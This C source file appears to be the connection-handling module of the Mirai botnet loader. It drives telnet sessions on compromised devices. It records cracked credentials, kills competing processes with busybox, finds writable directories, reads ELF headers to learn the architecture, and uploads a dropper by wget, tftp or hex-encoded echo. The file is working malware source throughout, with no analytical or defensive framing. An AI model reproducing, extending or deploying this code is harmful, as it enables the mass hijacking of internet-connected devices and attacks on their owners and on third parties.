#include <sys/socket.h>
#include <arpa/inet.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <ctype.h>
#include <time.h>
#include <unistd.h>
#include <pthread.h>
#include "headers/includes.h"
#include "headers/connection.h"
#include "headers/server.h"
#include "headers/binary.h"
#include "headers/util.h"

void connection_open(struct connection *conn)
{
    pthread_mutex_lock(&conn->lock);

    conn->rdbuf_pos = 0;
    memset(conn->rdbuf, 0, sizeof(conn->rdbuf));
    conn->last_recv = time(NULL);
    conn->timeout = MIRAI_LOADER_TIMEOUT;
    conn->echo_load_pos = 0;
    conn->state_telnet = TELNET_CONNECTING;
    conn->success = FALSE;
    conn->open = TRUE;
    conn->bin = NULL;
    conn->retry_bin = FALSE;
    conn->ctrlc_retry = FALSE;
    conn->output_buffer.data[0] = '\0';
    conn->output_buffer.deadline = 0;
#ifdef DEBUG
    printf("[FD%d] Called connection_open\n", conn->fd);
#endif

    pthread_mutex_unlock(&conn->lock);
}

void connection_close(struct connection *conn)
{
    pthread_mutex_lock(&conn->lock);

    if (conn->open)
    {
#ifdef DEBUG
        printf("[FD%d] Shut down connection\n", conn->fd);
#endif
        memset(conn->output_buffer.data, 0, sizeof(conn->output_buffer.data));
        conn->output_buffer.deadline = 0;
        conn->last_recv = 0;
        conn->open = FALSE;
        conn->retry_bin = FALSE;
        conn->ctrlc_retry = FALSE;
        memset(conn->rdbuf, 0, sizeof(conn->rdbuf));
        conn->rdbuf_pos = 0;

        if (conn->srv != NULL)
        {
            if (conn->success)
            {
                ATOMIC_INC(&conn->srv->total_successes);
                fprintf(stderr, "OK|%d.%d.%d.%d:%d %s:%s %s\n",
                        conn->info.addr & 0xff, (conn->info.addr >> 8) & 0xff,
                        (conn->info.addr >> 16) & 0xff, (conn->info.addr >> 24) & 0xff,
                        ntohs(conn->info.port),
                        conn->info.user, conn->info.pass, conn->info.arch);
            }
            else
            {
                ATOMIC_INC(&conn->srv->total_failures);
                fprintf(stderr, "ERR|%d.%d.%d.%d:%d %s:%s %s|%d\n",
                        conn->info.addr & 0xff, (conn->info.addr >> 8) & 0xff,
                        (conn->info.addr >> 16) & 0xff, (conn->info.addr >> 24) & 0xff,
                        ntohs(conn->info.port),
                        conn->info.user, conn->info.pass, conn->info.arch,
                        conn->state_telnet);
            }
        }
    }
    conn->state_telnet = TELNET_CLOSED;

    if (conn->fd != -1)
    {
        close(conn->fd);
        conn->fd = -1;
        if (conn->srv != NULL)
            ATOMIC_DEC(&conn->srv->curr_open);
    }

    pthread_mutex_unlock(&conn->lock);
}

int connection_consume_iacs(struct connection *conn)
{
    int consumed = 0;
    uint8_t *ptr = conn->rdbuf;

    while (consumed < (int)conn->rdbuf_pos)
    {
        int i;

        if (*ptr != 0xff)
            break;
        else
        {
            if (!can_consume(conn, ptr, 1))
                break;
            if (ptr[1] == 0xff)
            {
                ptr += 2;
                consumed += 2;
                continue;
            }
            else if (ptr[1] == 0xfd)
            {
                uint8_t tmp1[3] = {255, 251, 31};
                uint8_t tmp2[9] = {255, 250, 31, 0, 80, 0, 24, 255, 240};

                if (!can_consume(conn, ptr, 2))
                    break;
                if (ptr[2] == 31)
                {
                    ptr += 3;
                    consumed += 3;
                    if (!util_sockprintf(conn->fd, "%.*s", 3, (char *)tmp1))
                    {
                        connection_close(conn);
                        return consumed;
                    }
                    send(conn->fd, tmp2, 9, MSG_NOSIGNAL);
                    continue;
                }
            }

            {
                if (!can_consume(conn, ptr, 2))
                    break;

                for (i = 0; i < 3; i++)
                {
                    if (ptr[i] == 0xfd)
                        ptr[i] = 0xfc;
                    else if (ptr[i] == 0xfb)
                        ptr[i] = 0xfd;
                }

                send(conn->fd, ptr, 3, MSG_NOSIGNAL);
                ptr += 3;
                consumed += 3;
            }
        }
    }

    return consumed;
}

int connection_consume_login_prompt(struct connection *conn)
{
    int i, prompt_ending = -1;

    for (i = (int)conn->rdbuf_pos - 1; i >= 0; i--)
    {
        if (conn->rdbuf[i] == ':' || conn->rdbuf[i] == '>' || conn->rdbuf[i] == '$' ||
            conn->rdbuf[i] == '#' || conn->rdbuf[i] == '%')
        {
#ifdef DEBUG
            printf("matched login prompt at %d, \"%c\"\n", i, conn->rdbuf[i]);
#endif
            prompt_ending = i + 1;
            break;
        }
    }

    if (prompt_ending == -1)
    {
        int tmp;

        if ((tmp = util_memsearch(conn->rdbuf, conn->rdbuf_pos, "ogin", 4)) != -1)
            prompt_ending = tmp;
        else if ((tmp = util_memsearch(conn->rdbuf, conn->rdbuf_pos, "enter", 5)) != -1)
            prompt_ending = tmp;
    }

    return prompt_ending == -1 ? 0 : prompt_ending;
}

int connection_consume_password_prompt(struct connection *conn)
{
    int i, prompt_ending = -1;

    for (i = (int)conn->rdbuf_pos - 1; i >= 0; i--)
    {
        if (conn->rdbuf[i] == ':' || conn->rdbuf[i] == '>' || conn->rdbuf[i] == '$' ||
            conn->rdbuf[i] == '#' || conn->rdbuf[i] == '%')
        {
#ifdef DEBUG
            printf("matched password prompt at %d, \"%c\"\n", i, conn->rdbuf[i]);
#endif
            prompt_ending = i + 1;
            break;
        }
    }

    if (prompt_ending == -1)
    {
        int tmp;

        if ((tmp = util_memsearch(conn->rdbuf, conn->rdbuf_pos, "assword", 7)) != -1)
            prompt_ending = tmp;
    }

    return prompt_ending == -1 ? 0 : prompt_ending;
}

int connection_consume_prompt(struct connection *conn)
{
    int i;

    for (i = (int)conn->rdbuf_pos - 1; i >= 0; i--)
    {
        if (conn->rdbuf[i] == ':' || conn->rdbuf[i] == '>' || conn->rdbuf[i] == '$' ||
            conn->rdbuf[i] == '#' || conn->rdbuf[i] == '%')
        {
#ifdef DEBUG
            printf("matched any prompt at %d, \"%c\"\n", i, conn->rdbuf[i]);
#endif
            return i + 1;
        }
    }

    return 0;
}

int connection_consume_verify_login(struct connection *conn)
{
    int prompt_ending = util_memsearch(conn->rdbuf, conn->rdbuf_pos, TOKEN_RESPONSE,
                                       (int)strlen(TOKEN_RESPONSE));

    return prompt_ending == -1 ? 0 : prompt_ending;
}

int connection_consume_psoutput(struct connection *conn)
{
    int offset;
    char *start = (char *)conn->rdbuf;
    int i, ii;

    offset = util_memsearch(conn->rdbuf, conn->rdbuf_pos, TOKEN_RESPONSE,
                            (int)strlen(TOKEN_RESPONSE));

    for (i = 0; i < (offset == -1 ? (int)conn->rdbuf_pos : offset); i++)
    {
        if (conn->rdbuf[i] == '\r')
            conn->rdbuf[i] = 0;
        else if (conn->rdbuf[i] == '\n')
        {
            uint8_t option_on = 0;
            BOOL last_character_was_space = FALSE;
            char *pid_str = NULL, *proc_name = NULL;

            conn->rdbuf[i] = 0;
            for (ii = 0; ii < ((char *)&conn->rdbuf[i] - start); ii++)
            {
                if (start[ii] == ' ' || start[ii] == '\t' || start[ii] == 0)
                {
                    if (option_on > 0 && !last_character_was_space)
                        option_on++;
                    start[ii] = 0;
                    last_character_was_space = TRUE;
                }
                else
                {
                    if (option_on == 0)
                    {
                        pid_str = &start[ii];
                        option_on++;
                    }
                    else if (option_on >= 3 && option_on <= 5 && last_character_was_space)
                    {
                        proc_name = &start[ii];
                    }
                    last_character_was_space = FALSE;
                }
            }

            if (pid_str != NULL && proc_name != NULL)
            {
                int pid = atoi(pid_str);
                int len_proc_name = (int)strlen(proc_name);

#ifdef DEBUG
                printf("pid: %d, proc_name: %s\n", pid, proc_name);
#endif

                if (pid != 1 && (strcmp(proc_name, "init") == 0 || strcmp(proc_name, "[init]") == 0))
                    util_sockprintf(conn->fd, "/bin/busybox kill -9 %d\r\n", pid);
                else if (pid > 400)
                {
                    int num_count = 0;
                    int num_alphas = 0;

                    for (ii = 0; ii < len_proc_name; ii++)
                    {
                        if (proc_name[ii] >= '0' && proc_name[ii] <= '9')
                            num_count++;
                        else if ((proc_name[ii] >= 'a' && proc_name[ii] <= 'z') ||
                                 (proc_name[ii] >= 'A' && proc_name[ii] <= 'Z'))
                        {
                            num_alphas++;
                            break;
                        }
                    }

                    if (num_alphas == 0 && num_count > 0)
                    {
#ifdef DEBUG
                        printf("Killing suspicious process (pid=%d, name=%s)\n", pid, proc_name);
#endif
                        util_sockprintf(conn->fd, "/bin/busybox kill -9 %d\r\n", pid);
                    }
                }
            }

            start = (char *)conn->rdbuf + i + 1;
        }
    }

    if (offset == -1)
    {
        if (conn->rdbuf_pos > RDBUF_SIZE - 512)
        {
            uint16_t keep = 256;
            memmove(conn->rdbuf, conn->rdbuf + conn->rdbuf_pos - keep, keep);
            conn->rdbuf_pos = keep;
            conn->rdbuf[keep] = 0;
        }
        return 0;
    }

    for (i = 0; i < (int)conn->rdbuf_pos; i++)
    {
        if (conn->rdbuf[i] == 0)
            conn->rdbuf[i] = ' ';
    }
    return offset;
}

static int split_fields(char *line, char **fields, int max_fields)
{
    int count = 0;
    char *p = line;

    while (*p != '\0' && count < max_fields)
    {
        while (*p != '\0' && isspace((unsigned char)*p))
            p++;
        if (*p == '\0')
            break;
        fields[count++] = p;
        while (*p != '\0' && !isspace((unsigned char)*p))
            p++;
        if (*p != '\0')
            *p++ = '\0';
    }
    return count;
}

int connection_consume_mounts(struct connection *conn)
{
    char linebuf[512];
    size_t linebuf_pos = 0;
    BOOL discarding = FALSE;
    int i;
    int prompt_ending = util_memsearch(conn->rdbuf, conn->rdbuf_pos, TOKEN_RESPONSE,
                                       (int)strlen(TOKEN_RESPONSE));

    if (prompt_ending == -1)
        return 0;

    for (i = 0; i < prompt_ending; i++)
    {
        if (conn->rdbuf[i] == '\n')
        {
            if (!discarding)
            {
                char *fields[6];
                int field_count;

                linebuf[linebuf_pos] = '\0';
                field_count = split_fields(linebuf, fields, 6);
                if (field_count >= 4)
                {
                    char *path = fields[1];
                    char *mnt_info = fields[3];
                    size_t path_len = strlen(path);

                    if (path_len > 0 && path_len < 128 && path[0] == '/' &&
                        util_memsearch(mnt_info, (int)strlen(mnt_info), "rw", 2) != -1)
                    {
                        char quoted[512];

                        if (path_len > 1 && path[path_len - 1] == '/')
                            path[--path_len] = '\0';
                        if (util_shell_quote(path, quoted, sizeof(quoted)))
                        {
                            util_sockprintf(conn->fd,
                                            "/bin/busybox echo -e '%s'%s > %s/.nippon; "
                                            "/bin/busybox cat %s/.nippon; "
                                            "/bin/busybox rm %s/.nippon\r\n",
                                            VERIFY_STRING_HEX, quoted, quoted, quoted, quoted);
                        }
                    }
                }
            }
            linebuf_pos = 0;
            discarding = FALSE;
        }
        else if (conn->rdbuf[i] != '\r')
        {
            if (linebuf_pos >= sizeof(linebuf) - 1)
            {
                discarding = TRUE;
                linebuf_pos = 0;
            }
            else if (!discarding)
                linebuf[linebuf_pos++] = (char)conn->rdbuf[i];
        }
    }

    util_sockprintf(conn->fd,
                    "/bin/busybox echo -e '%s/dev' > /dev/.nippon; "
                    "/bin/busybox cat /dev/.nippon; "
                    "/bin/busybox rm /dev/.nippon\r\n",
                    VERIFY_STRING_HEX);

    util_sockprintf(conn->fd, TOKEN_QUERY "\r\n");
    return prompt_ending;
}

int connection_consume_written_dirs(struct connection *conn)
{
    int end_pos, search_pos = 0;
    BOOL found_writeable = FALSE;

    end_pos = util_memsearch(conn->rdbuf, conn->rdbuf_pos, TOKEN_RESPONSE,
                             (int)strlen(TOKEN_RESPONSE));
    if (end_pos == -1)
        return 0;

    while (search_pos < end_pos)
    {
        int rel = util_memsearch(conn->rdbuf + search_pos, end_pos - search_pos,
                                 VERIFY_STRING_CHECK, (int)strlen(VERIFY_STRING_CHECK));
        int path_start, path_end, path_len;
        char path[128];
        char quoted[512];
        char *pch;

        if (rel == -1)
            break;
        path_start = search_pos + rel;
        if (path_start >= end_pos)
            break;

        path_end = path_start;
        while (path_end < end_pos && conn->rdbuf[path_end] != '\n' &&
               conn->rdbuf[path_end] != '\r' && conn->rdbuf[path_end] != '\0')
            path_end++;
        path_len = path_end - path_start;
        search_pos = path_end > search_pos ? path_end : path_start + 1;

        if (path_len <= 0 || path_len >= (int)sizeof(path) || conn->rdbuf[path_start] != '/')
            continue;
        memcpy(path, conn->rdbuf + path_start, (size_t)path_len);
        path[path_len] = '\0';
        if (path_len > 1 && path[path_len - 1] == '/')
            path[--path_len] = '\0';

        if (!util_shell_quote(path, quoted, sizeof(quoted)))
            continue;

        util_sockprintf(conn->fd, "rm %s/.t; rm %s/.sh; rm %s/.human\r\n",
                        quoted, quoted, quoted);

        if (!found_writeable && path_len < (int)sizeof(conn->info.writedir))
        {
            pch = path;
            memcpy(conn->info.writedir, pch, (size_t)path_len + 1);
            found_writeable = TRUE;
        }
    }

    if (!found_writeable)
    {
        connection_close(conn);
        return 0;
    }

    return end_pos;
}

int connection_consume_copy_op(struct connection *conn)
{
    int offset = util_memsearch(conn->rdbuf, conn->rdbuf_pos, TOKEN_RESPONSE,
                                (int)strlen(TOKEN_RESPONSE));

    return offset == -1 ? 0 : offset;
}

static BOOL detect_elf_arch(struct connection *conn)
{
    int search_from = 0;

    while (search_from + 3 <= (int)conn->rdbuf_pos)
    {
        int rel = util_memsearch(conn->rdbuf + search_from, conn->rdbuf_pos - search_from, "ELF", 3);
        int match_end, start, machine;
        struct elf_hdr ehdr;

        if (rel == -1)
            break;
        match_end = search_from + rel;
        start = match_end - 3;
        if (start < 0)
        {
            search_from = match_end;
            continue;
        }
        if (start + (int)sizeof(ehdr) > (int)conn->rdbuf_pos)
            return FALSE;
        if (conn->rdbuf[start] != 0x7f)
        {
            search_from = match_end;
            continue;
        }

        memcpy(&ehdr, conn->rdbuf + start, sizeof(ehdr));
        if (ehdr.e_ident[EI_DATA] != EE_LITTLE && ehdr.e_ident[EI_DATA] != EE_BIG)
        {
            search_from = match_end;
            continue;
        }

        machine = ehdr.e_machine;
#ifdef LOADER_LITTLE_ENDIAN
        if (ehdr.e_ident[EI_DATA] == EE_BIG)
            machine = ntohs(ehdr.e_machine);
#elif defined(LOADER_BIG_ENDIAN)
        if (ehdr.e_ident[EI_DATA] == EE_LITTLE)
            machine = ntohs(ehdr.e_machine);
#endif

        if (machine == EM_ARM || machine == EM_AARCH64)
            strcpy(conn->info.arch, "arm");
        else if (machine == EM_MIPS || machine == EM_MIPS_RS3_LE)
        {
            if (ehdr.e_ident[EI_DATA] == EE_LITTLE)
                strcpy(conn->info.arch, "mpsl");
            else
                strcpy(conn->info.arch, "mips");
        }
        else if (machine == EM_386 || machine == EM_486 || machine == EM_860 || machine == EM_X86_64)
            strcpy(conn->info.arch, "x86");
        else if (machine == EM_SPARC || machine == EM_SPARC32PLUS || machine == EM_SPARCV9)
            strcpy(conn->info.arch, "spc");
        else if (machine == EM_68K || machine == EM_88K)
            strcpy(conn->info.arch, "m68k");
        else if (machine == EM_PPC || machine == EM_PPC64)
            strcpy(conn->info.arch, "ppc");
        else if (machine == EM_SH)
            strcpy(conn->info.arch, "sh4");
        else
        {
            conn->info.arch[0] = '\0';
            connection_close(conn);
            return FALSE;
        }

        conn->info.has_arch = TRUE;
        return TRUE;
    }

    return FALSE;
}

int connection_consume_arch(struct connection *conn)
{
    int offset;

    if (!conn->info.has_arch)
    {
        if (!detect_elf_arch(conn))
        {
            if (conn->open && conn->rdbuf_pos > RDBUF_SIZE - 256)
            {
                uint16_t keep = 192;
                memmove(conn->rdbuf, conn->rdbuf + conn->rdbuf_pos - keep, keep);
                conn->rdbuf_pos = keep;
                conn->rdbuf[keep] = 0;
            }
            return 0;
        }
    }

    offset = util_memsearch(conn->rdbuf, conn->rdbuf_pos, TOKEN_RESPONSE,
                            (int)strlen(TOKEN_RESPONSE));
    if (offset != -1)
        return offset;

    if (conn->rdbuf_pos > RDBUF_SIZE - 512)
    {
        uint16_t keep = 256;
        memmove(conn->rdbuf, conn->rdbuf + conn->rdbuf_pos - keep, keep);
        conn->rdbuf_pos = keep;
        conn->rdbuf[keep] = 0;
    }
    return 0;
}

int connection_consume_arm_subtype(struct connection *conn)
{
    int offset = util_memsearch(conn->rdbuf, conn->rdbuf_pos, TOKEN_RESPONSE,
                                (int)strlen(TOKEN_RESPONSE));

    if (offset == -1)
        return 0;

    if (util_memsearch(conn->rdbuf, offset, "ARMv7", 5) != -1 ||
        util_memsearch(conn->rdbuf, offset, "ARMv6", 5) != -1)
    {
#ifdef DEBUG
        printf("[FD%d] Arch has ARMv7!\n", conn->fd);
#endif
        strcpy(conn->info.arch, "arm7");
    }

    return offset;
}

int connection_consume_upload_methods(struct connection *conn)
{
    int offset = util_memsearch(conn->rdbuf, conn->rdbuf_pos, TOKEN_RESPONSE,
                                (int)strlen(TOKEN_RESPONSE));

    if (offset == -1)
        return 0;

    if (util_memsearch(conn->rdbuf, offset, "wget: applet not found", 22) == -1)
        conn->info.upload_method = UPLOAD_WGET;
    else if (util_memsearch(conn->rdbuf, offset, "tftp: applet not found", 22) == -1)
        conn->info.upload_method = UPLOAD_TFTP;
    else
        conn->info.upload_method = UPLOAD_ECHO;

    return offset;
}

int connection_upload_echo(struct connection *conn)
{
    int offset = util_memsearch(conn->rdbuf, conn->rdbuf_pos, TOKEN_RESPONSE,
                                (int)strlen(TOKEN_RESPONSE));

    if (offset == -1)
        return 0;

    if (conn->bin == NULL || conn->bin->hex_payloads == NULL)
    {
        connection_close(conn);
        return 0;
    }

    if (conn->echo_load_pos >= conn->bin->hex_payloads_len)
        return offset;

    if (conn->bin->hex_payloads[conn->echo_load_pos] == NULL)
    {
        connection_close(conn);
        return 0;
    }

    util_sockprintf(conn->fd, "echo -ne '%s' %s " FN_DROPPER "; " TOKEN_QUERY "\r\n",
                    conn->bin->hex_payloads[conn->echo_load_pos],
                    (conn->echo_load_pos == 0) ? ">" : ">>");
    conn->echo_load_pos++;

    memmove(conn->rdbuf, conn->rdbuf + offset, conn->rdbuf_pos - (uint16_t)offset);
    conn->rdbuf_pos -= (uint16_t)offset;
    conn->rdbuf[conn->rdbuf_pos] = 0;

    return 0;
}

int connection_upload_wget(struct connection *conn)
{
    int offset = util_memsearch(conn->rdbuf, conn->rdbuf_pos, TOKEN_RESPONSE,
                                (int)strlen(TOKEN_RESPONSE));

    return offset == -1 ? 0 : offset;
}

int connection_upload_tftp(struct connection *conn)
{
    int offset = util_memsearch(conn->rdbuf, conn->rdbuf_pos, TOKEN_RESPONSE,
                                (int)strlen(TOKEN_RESPONSE));

    if (offset == -1)
        return 0;

    if (util_memsearch(conn->rdbuf, offset, "Permission denied", 17) != -1)
        return -offset;

    if (util_memsearch(conn->rdbuf, offset, "timeout", 7) != -1)
        return -offset;

    if (util_memsearch(conn->rdbuf, offset, "illegal option", 14) != -1)
        return -offset;

    return offset;
}

/*
 * Returns 0 if the completion token has not arrived, a positive consume count
 * on success, and a negative consume count when the payload reported failure.
 */
int connection_verify_payload(struct connection *conn)
{
    int offset = util_memsearch(conn->rdbuf, conn->rdbuf_pos, EXEC_RESPONSE,
                                (int)strlen(EXEC_RESPONSE));

    if (offset == -1)
        return 0;

    if (util_memsearch(conn->rdbuf, offset, "listening tun0", 14) != -1)
        return -offset;
    return offset;
}

int connection_consume_cleanup(struct connection *conn)
{
    int offset = util_memsearch(conn->rdbuf, conn->rdbuf_pos, TOKEN_RESPONSE,
                                (int)strlen(TOKEN_RESPONSE));

    return offset == -1 ? 0 : offset;
}
